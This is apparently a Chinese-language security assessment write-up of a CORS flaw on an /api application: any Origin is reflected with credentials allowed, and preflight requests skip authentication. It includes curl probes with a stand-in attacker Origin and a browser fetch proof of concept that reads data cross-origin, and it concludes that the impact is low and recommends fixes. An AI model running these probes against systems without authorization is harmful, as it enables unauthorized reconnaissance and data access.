# /api 应用 CORS 反射任意 Origin + 恒 Allow-Credentials: true，OPTIONS 预检先于鉴权短路

> 两轮实测合并：curl 层（finding 1037）+ 真实浏览器端到端（finding 1153）。所有 host/ip 用占位符替换，复用时填实际目标。

## 一、前置条件
- 零账号、零 Cookie、零 Authorization / token，只需能自定义 `Origin` 请求头。
- 主站 443 直连即可；裸 IP 后端需 `--noproxy '*'`（并 `-k` 跳过证书校验）。
- 串行、`--http1.1`、间隔约 1.3s，避免并发把 WAF 打起来造成假阴性。
- 浏览器验证需要一个可控页面源（本地 `python3 -m http.server 18080` 即可）与 headless Chromium。

## 二、三步判定（curl）

### ① 白名单端点：Origin 被逐字反射 + ACAC=true
```bash
curl -sk --http1.1 -D - -o /dev/null \
  -H "User-Agent: Mozilla/5.0" \
  -H "Origin: https://evil-i46041.example" \
  https://<host>/api/config/system
```
实测响应头：
```
HTTP/1.1 200 OK
Server: nginx
Access-Control-Allow-Origin: https://evil-i46041.example     ← 原样反射，非固定值、非白名单
Access-Control-Allow-Credentials: true                       ← 同时允许携带凭据
Access-Control-Expose-Headers: Access-Control-Allow-Headers, Access-Control-Allow-Methods, Access-Control-Allow-Origin, Access-Control-Max-Age
Vary: Origin
Vary: Access-Control-Request-Method
Vary: Access-Control-Request-Headers
（Set-Cookie: 无）
```

### ② 受保护端点：同样反射（证明是全局/上游级配置，不是某端点漏配）
```bash
curl -sk --http1.1 -D - -H "Origin: https://evil-i46041.example" https://<host>/api/user/info
```
→ 200 + 同样两条 CORS 头；body：`{"code":401,"message":"您的登录会话已过期，请重新登录","succeed":false}`

### ③ 裸 IP 后端预检：免鉴权放行，并显式允许 authorization 头
```bash
curl -sk --noproxy '*' --http1.1 -X OPTIONS -D - -o /dev/null \
  -H "Origin: https://evil-i46041.example" \
  -H "Access-Control-Request-Method: POST" \
  -H "Access-Control-Request-Headers: authorization,content-type" \
  https://<ip>:8457/api/user/info
```
→
```
HTTP/1.1 200 OK / Content-Length: 0
Access-Control-Allow-Origin: https://evil-i46041.example
Access-Control-Allow-Credentials: true
Access-Control-Allow-Methods: GET,POST,PUT,DELETE
Access-Control-Allow-Headers: authorization, content-type
Access-Control-Max-Age: 3600
Server: openresty
```

### ④ Origin 变体矩阵（证明纯反射、无白名单）
| Origin 取值 | 返回的 ACAO | ACAC |
|---|---|---|
| `https://evil.example` | `https://evil.example` | true |
| `null` | `null` | true |
| `http://evil.example`（明文） | `http://evil.example` | true |
| `https://evil.<同根子域>` | 原样 | true |
| 不发 Origin | 不返回该头 | — |

## 三、判据（三条同时成立才作数）
1. `Access-Control-Allow-Origin` **逐字等于**验证者自定义的 Origin（不是 `*`、不是固定白名单）；
2. 同时存在 `Access-Control-Allow-Credentials: true`（注意：ACAO 为 `*` 时 ACAC 会被浏览器忽略，那种情况不算）；
3. 受保护端点与白名单端点表现一致 ⇒ 全局配置，且 OPTIONS 在鉴权之前就返回 200。

## 四、OPTIONS 对照矩阵（方法论纠正，很值钱）
| 请求 | 结果 |
|---|---|
| `OPTIONS /api/zzz_<随机串>`（杜撰的假叶子） | 200 / 0B |
| `OPTIONS /api/user/info`（受保护） | 200 / 0B |
| `OPTIONS /api/config/system`（真白名单） | 200 / 0B |
| `OPTIONS /api-aty/actuator`（另一上游） | 403 / 0B |

⇒ 前三者同形 ⇒ OPTIONS 由 CORS 过滤器在 `/api` 统一鉴权**之前**短路应答。
⇒ **OPTIONS 对本应用的端点存在性零区分度，不能当路由预言机使用**（与 Spring 404 会回显 path 的那套预言机不同源，切勿混用；否则会把一大堆不存在的路径误判为"存活路由"）。

## 五、真实浏览器端到端验证（决定性证据，不能只靠 curl）

仅凭 curl 看到 ACAO/ACAC 只能证明"头返回了"，浏览器是否放行必须实测。做法：本地起页面源，页面内 fetch 目标域，读响应体与 `document.cookie`。

```bash
# 本地页面源
cd /tmp/poc && python3 -m http.server 18080
# 页面内（file: channel.html）
```

```javascript
// [1] 零凭据即可读的白名单数据 —— 期望跨域成功
fetch('https://<host>/api/activity/queryWelfareDetailList?size=3',{credentials:'include'})
  .then(r=>r.text()).then(t=>console.log('[1] welfare status',r.status,t));

// [2] 上传类简单请求 —— 观察跨域写是否打通
fetch('https://<host>/api/img/upload',{method:'POST',body:formData,credentials:'include'});

// [3] 受保护端点 + Cookie 可见性 —— 期望 401 且 cookie 为空
fetch('https://<host>/api/user/info',{credentials:'include'}).then(r=>r.text());
console.log('[3] document.cookie=',document.cookie);
```

```bash
chromium --headless=new --no-sandbox --proxy-server='direct://' \
  --virtual-time-budget=25000 http://127.0.0.1:18080/channel.html
```

实测回显：
```
[1] welfare status=200 json={"code":0,"data":[{"id":2044509,"activityId":70,"createDatetime":1794225579000,"money":1.94,...}]}
[2] ERR TypeError: Failed to fetch
[3] document.cookie=(empty)
[3] userinfo status=200 body={"code":401,"message":"您的登录会话已过期，请重新登录","succeed":false}
```
判读：
- `[1]` 成功 ⇒ **跨域读取真实成立**（浏览器仅暴露 safelisted 响应头，服务端 ACAO/ACAC 已由 curl 侧证实为反射值/true）；
- `[2]` 失败是浏览器侧 CORS 拒绝写（服务端并不拦），说明"读"面成立而"写"面在浏览器里不成立；
- `[3]` 关键：`document.cookie` 为空 且 受保护端点 401 ⇒ 即便 ACAC=true，浏览器也没有凭据可带 ⇒ 影响上限被锁死。

## 六、为什么 ACAC:true 无法升级为凭据跨域读取（三重实测）

### 6.1 全站 Set-Cookie 普查
`/`、`/cms/forum`、`/api/config/system`、`/api/captcha/code`、`/api/tenant/setting/getConfig`、`/tl/api/internal/lottery/info/allOpenInfo` 均 `set-cookie=0`；**仅** `/api/img/upload` 下发 `Set-Cookie: JSESSIONID=...; path=/`（无 Domain/SameSite/Secure）。
携该 JSESSIONID 访问 `/api/user/info`、`/api/order/list`、`/api/withdraw/list`、`/api/user/wallet` 全部返回 86B / md5=288a55e1，与无 Cookie 对照逐字节同形 ⇒ **JSESSIONID 不参与鉴权**。

### 6.2 认证载体矩阵（12 档，全部同形 86B/md5=288a55e1）
`Authorization: Bearer <random>`、`token` 头、`X-Token`、`X-Auth-Token`、`Cookie: token/Authorization/ACCESS_TOKEN/SESSION/JSESSIONID`、`?token=`、`client-type+device-id+token` —— 无一例外落统一鉴权拒绝。
⇒ 统一 401 的 86B/md5=288a55e1 是该站的"鉴权拒绝指纹"，可作为后续测试的基线比对值。

### 6.3 前端 JS 静态分析（16 个 chunk，约 2.5MB，落盘后本地 grep）
- `document.cookie` 命中 **0** 处；
- token 取自 `localStorage.getItem('access_token')` / `sessionStorage`；
- 请求头拼装为 `"Authorization": "Bearer " + token`。
⇒ 会话是 Bearer 头，**浏览器跨域绝不会自动附带自定义头**，ACAC=true 没有可利用的凭据载体。

## 七、影响判定（low）与升级条件
1. 配置缺陷本身确凿且全局：ACAO 反射任意 Origin + ACAC=true，白名单端点与受保护端点一视同仁，含 `null` 与明文 `http://`；
2. 实测可跨域读取的数据（**这些数据本来就零凭据直连可读**，CORS 只把"任何人直接读"变成"通过受害者浏览器读"，不新增数据面）：
   - `/api/config/system` 3316B（租户全量配置：`isEnableSign=0`、`smsSwitch`、`sportConfig`、客服/下载域）
   - `/api/activity/queryWelfareDetailList?size=3` 863B（真实派发记录 id/activityId/money/createDatetime）
   - `/api/game/queryGameKindList` 71665B
   - `/api/captcha/code?name=image` 5068B（captchaKey + PNG）
3. 预检短路还意味着 **OPTIONS 对端点存在性零区分度**（见第四节）；
4. **升级条件**：一旦前端把 token 改放 Cookie（尤其 `SameSite=None`），或服务端新增依赖 Cookie 的鉴权端点，本缺陷立即升级为跨域凭据读取面（high）。

## 八、对业务主线的阴性结论（入金/订单/账变族，实测 16 条）
经 CORS 面（带 evil Origin）扫以下端点：
`/api/recharge/getLastOrder`、`/api/recharge/order/list`、`/api/recharge/record`、`/api/order/list`、`/api/order/queryOrderList`、`/api/order/getOrderList`、`/api/bill/queryList`、`/api/bill/list`、`/api/user/balance`、`/api/wallet/balance`、`/api/recharge/config`、`/api/recharge/payChannel/list`、`/api/recharge/channel/list`、`/api/pay/channel/list`、`/api/tenant/setting/getPayConfig`
→ **全部 86B / md5=288a55e1**（ACAO 头都有，但 body 统一鉴权拒绝）；`/api/config/pay` → 404（Spring 错误体回显 path）。
⇒ **CORS 面不构成入金端点数据的读取或伪造通道**，不要在这条线上继续投入。

## 九、证伪条件
- 带自定义 Origin 的请求返回 `Access-Control-Allow-Origin: *`、或固定白名单值、或根本不回显验证者 Origin ⇒ 「任意 Origin 反射」不成立；
- OPTIONS 需要鉴权（401/403）、不返回 CORS 头 ⇒ 预检短路不成立；
- **存在任一"鉴权真实依赖 Cookie（非 Authorization 头）"的端点** ⇒ ACAC:true 立即升级为跨域凭据读取面，严重度必须上调；
- 若另一入口（如主站）不可达，结论只覆盖实测到的入口，不要外推。

## 十、失败时的常见原因
- **ACAO 变成了站点自身域名**：说明该部署已改为白名单/同源校验（即已修复）。
- **OPTIONS 404**：请求打到了静态层或另一个 vhost；先用 GET 一个已知存在的路径确认 host/端口。
- **两个入口表现不一致**：主站 443 与裸 IP 后端可能是不同版本的 CORS 过滤器，分别记录，不要合并成一条结论。
- **经代理后全部不反射**：代理可能剥离 Origin 或改写响应头，必须 `--noproxy '*'` 直连复核。
- **把 OPTIONS 200 当作"接口存在"**：见第四节，本应用会误判。
- **curl 看到 ACAC=true 就定 high**：错误。必须补浏览器验证 + 凭据载体调查（Set-Cookie 普查 / 认证头矩阵 / JS 静态分析）才能定级。

## 十一、修复建议
按显式白名单校验 Origin（不做反射），`Access-Control-Allow-Credentials` 仅在必要时开启，预检在鉴权之后处理；同时注意 `Vary: Origin` 不能替代白名单。